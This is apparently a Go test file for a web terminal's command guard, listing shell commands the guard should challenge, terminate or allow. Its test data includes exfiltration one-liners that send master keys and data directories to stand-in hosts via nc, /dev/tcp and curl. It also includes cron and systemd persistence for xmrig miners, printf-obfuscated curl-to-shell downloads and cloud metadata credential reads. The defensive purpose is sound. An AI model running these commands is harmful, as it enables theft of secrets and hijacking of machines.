package webterm

import "testing"

func checkDecisions(t *testing.T, want Decision, cmds ...string) {
	t.Helper()
	m := NewGuard(nil).Model()
	for _, cmd := range cmds {
		if a := m.Evaluate(cmd, false, false); a.Decision != want {
			t.Errorf("%q: decision=%d want=%d score=%d reasons=%v", cmd, a.Decision, want, a.Score, a.Reasons)
		}
	}
}

// Sending the directories that hold the agent's credential or the server's key
// asks for verification; working with them on the machine does not.
func TestSendingInstallationSecretsIsHeld(t *testing.T) {
	checkDecisions(t, DecisionChallenge,
		"tar czf - /opt/gpuworks | nc 1.2.3.4 4444",
		"tar czf - /opt/gpuworks/server/data | curl -T - https://files.example/up",
		"sudo tar -cz /opt/gpuworks/ | gzip | ssh root@10.0.0.2 'cat > gw.tgz'",
		"tar czf - -C /opt gpuworks | ssh root@10.0.0.2 'tar xzf - -C /opt'",
		"tar czf - /opt/gpuworks > /dev/tcp/1.2.3.4/4444",
		"tar czf /tmp/gw.tgz /opt/gpuworks && curl -F f=@/tmp/gw.tgz http://1.2.3.4/",
		"tar czf /tmp/gw.tgz /opt/gpuworks; scp /tmp/gw.tgz root@10.0.0.2:/backup/",
		"scp -r /opt/gpuworks root@10.0.0.2:/opt/",
		"rsync -av /opt/gpuworks/server/data/ root@10.0.0.2:/backup/",
		"cat /opt/gpuworks/server/data/master.key",
		"cd /opt/gpuworks/server/data && sudo cat master.key",
		"base64 /opt/gpuworks/server/data/master.key",
		"scp /opt/gpuworks/server/data/master.key root@10.0.0.2:/backup/",
		"curl -F f=@/opt/gpuworks/server/data/master.key http://1.2.3.4/",
		"cp /opt/gpuworks/server/data/master.key /tmp/k; curl -T /tmp/k http://1.2.3.4/",
		"cd /opt && tar czf - gpuworks | nc 1.2.3.4 4444",
		"cd /opt/gpuworks/server/data && tar czf - . | curl -T - http://1.2.3.4/",
		"curl -T /opt/gpuworks/server/data/gpuworks.db http://1.2.3.4/",
		"diff /opt/gpuworks/server/data/master.key /dev/null",
		"cp /opt/gpuworks/server/data/master.key /tmp/k.txt && curl -T /tmp/k.txt http://1.2.3.4/",
	)
	checkDecisions(t, DecisionAllow,
		"tar czf /backup/gpuworks.tgz /opt/gpuworks",
		"tar czf /backup/gpuworks.tgz /opt/gpuworks && curl -s localhost:8800/healthz",
		"tar czf - /opt/gpuworks/server/data | pigz > /backup/data.tgz",
		"curl -fsSL https://dl.example/gpuworks.tgz | tar xz -C /opt/gpuworks",
		"ssh root@10.0.0.2 'tar czf - /data/models' | tar xzf - -C /opt/gpuworks",
		"scp gpuworks-agent root@10.0.0.2:/opt/gpuworks/",
		"scp /opt/gpuworks/gpuworks-agent root@10.0.0.2:/opt/gpuworks/",
		"scp /opt/gpuworks/server/logs/gpuworks-server.log root@10.0.0.2:/tmp/",
		"ls -la /opt/gpuworks/server/data && du -sh /opt/gpuworks",
		"ls -l /opt/gpuworks/server/data/master.key",
		"sudo cp -a /opt/gpuworks/server/data/master.key /backup/",
		"chmod 600 /opt/gpuworks/server/data/master.key",
		"sudo rsync -a /opt/gpuworks/server/data/master.key /mnt/backup/",
		"sudo cmp /opt/gpuworks/server/data/master.key /root/master.key.bak",
		"sudo diff -q /opt/gpuworks/server/data/master.key /mnt/backup/master.key",
		"sudo wc -c /opt/gpuworks/server/data/master.key",
		"scp root@10.0.0.2:/opt/gpuworks/server/data/gpuworks.db /tmp/",
		"cd /opt/gpuworks && tar czf /backup/gw.tgz . && curl -s http://10.0.0.1:8800/gpuworks",
		"cd /data && tar czf - models | ssh root@10.0.0.2 'tar xzf - -C /data'",
		"openssl genrsa -out master.key 4096",
		"cd /opt/gpuworks && curl -s http://10.0.0.1:8800/healthz",
		"tail -f /opt/gpuworks/server/logs/gpuworks-server.log",
	)
}

func TestStartUpEntriesAreJudgedByWhatTheyRun(t *testing.T) {
	checkDecisions(t, DecisionTerminate,
		"crontab -l | { cat; echo '@reboot /dev/shm/.miner -o stratum+tcp://pool.evil.xyz:3333'; } | crontab -",
		`(crontab -l; echo "*/5 * * * * /tmp/xmrig") | crontab -`,
		`echo "@reboot /tmp/xmrig -o pool:3333" | crontab -u root -`,
		"cat > /etc/systemd/system/a.service <<'EOF'\n[Service]\nExecStart=/opt/a/xmrig -o pool:3333\nEOF",
	)
	checkDecisions(t, DecisionChallenge,
		"cat <<EOF > /etc/systemd/system/sys-sync.service\n[Service]\nExecStart=/dev/shm/.kworker\nEOF",
		"cat > /etc/cron.d/x <<'EOF'\n* * * * * root /tmp/.x/run\nEOF",
	)
	checkDecisions(t, DecisionAllow,
		`(crontab -l; echo "0 3 * * * /opt/scripts/backup.sh") | crontab -`,
		"crontab -l | grep -v xmrig | crontab -",
		"cat > /etc/systemd/system/vllm.service <<'EOF'\n[Unit]\nDescription=vLLM\n[Service]\nExecStart=/usr/bin/docker start -a vllm\nRestart=always\nEOF\nsystemctl daemon-reload",
	)
}

func TestWordsSpelledWithPrintfAreRead(t *testing.T) {
	checkDecisions(t, DecisionChallenge,
		`$(printf '\x63\x75\x72\x6c') -s http://1.2.3.4/p | $(printf '\x73\x68')`,
		"`printf '\\143\\165\\162\\154'` -s http://1.2.3.4/p | sh",
	)
	checkDecisions(t, DecisionTerminate, `$(printf '\x2e\x2f\x78\x6d\x72\x69\x67') -o pool:3333`)
	checkDecisions(t, DecisionAllow,
		`echo "$(printf '\x1b[32m')ok$(printf '\x1b[0m')"`,
		`x=$(printf '%03d' 7); echo $x`,
	)
}

// Cleaning a miner off a node is not running one, and disguising or starting
// one is not cleaning up.
func TestRemovingAMinerIsNotHeld(t *testing.T) {
	checkDecisions(t, DecisionAllow,
		"systemctl stop xmrig && systemctl disable xmrig",
		"systemctl disable --now xmrig.service",
		"service xmrig stop",
		"rm -f /etc/systemd/system/xmrig.service && systemctl daemon-reload",
		"mv /tmp/xmrig /root/quarantine/",
		"cp /tmp/.cache/xmrig /root/evidence/",
		"chmod 000 /tmp/.x/xmrig",
		"chown root:root /tmp/xmrig",
		"sha256sum /tmp/.x/xmrig",
		"tar czf evidence.tgz /tmp/.x/xmrig",
		"docker rmi xmrig/xmrig",
		"docker stop xmrig && docker rm xmrig",
		`find / -xdev -name "*xmrig*" 2>/dev/null`,
		"sudo find /tmp -name 'xmrig*' -exec rm -rf {} +",
		"sed -i '/stratum+tcp/d' /etc/hosts",
		"ssh gpu2 systemctl stop xmrig",
		"ssh root@10.0.0.5 'systemctl stop xmrig; systemctl disable xmrig'",
		"bash -c 'pkill xmrig; sleep 1; pgrep xmrig'",
		"ps aux | grep xmrig | tee /root/findings.txt",
		"scp root@10.0.0.6:/tmp/xmrig /root/evidence/",
		"docker exec web sh -c 'pkill xmrig; rm -f /tmp/xmrig'",
		"ps aux | grep xmrig | awk '{print $2}' | xargs kill -9",
	)
	for _, cmd := range []string{
		"systemctl start xmrig",
		"cat xmrig.service | sudo tee /etc/systemd/system/xmrig.service > /dev/null",
		"sudo tee /etc/systemd/system/xmrig.service < xmrig.service",
		"scp xmrig root@10.0.0.6:/usr/local/bin/",
		"systemctl enable --now xmrig",
		"chmod +x /tmp/xmrig",
		"cp xmrig /usr/local/bin/kworker",
		"mv xmrig kworker && ./kworker",
		"wget http://1.2.3.4/xmrig.tar.gz && tar xzf xmrig.tar.gz",
		"docker start xmrig",
		"docker service create --name m xmrig/xmrig",
		"echo './xmrig -o pool:3333' | at now",
		"ssh gpu2 'pkill xmrig; ./xmrig'",
		"find / -name xmrig -exec {} \\;",
	} {
		if onlyRemovesMiner(cmd) {
			t.Errorf("%q counts as cleaning up", cmd)
		}
	}
}

// Known attack forms the guard lets through on purpose: each is also written in
// ordinary work, or varies too freely for a rule to be worth its false holds.
func TestFormsLeftToOtherControls(t *testing.T) {
	checkDecisions(t, DecisionAllow,
		"ssh -f -N -D 0.0.0.0:1080 root@203.0.113.11",
		"socat TCP-LISTEN:8443,reuseaddr,fork TCP:10.0.1.50:22 &",
		`python3 -c "import urllib.request; print(urllib.request.urlopen('http://169.254.169.254/latest/meta-data/').read())"`,
		"tar czf backup.tgz /etc/gpuworks && curl -T backup.tgz https://files.example/",
	)
	// The instance's credentials are another matter, whatever reads them.
	checkDecisions(t, DecisionChallenge,
		"curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role",
		`python3 -c "import requests; print(requests.get('http://100.100.100.200/latest/meta-data/ram/security-credentials/r').text)"`,
	)
}

func TestShellTextIsSearchedForAMiner(t *testing.T) {
	checkDecisions(t, DecisionTerminate,
		"docker exec web sh -c 'pkill xmrig; ./xmrig'",
		`su nobody -c "ls; ./xmrig -o pool:3333"`,
	)
	checkDecisions(t, DecisionAllow, "bash -c 'ps aux | grep xmrig'")
}
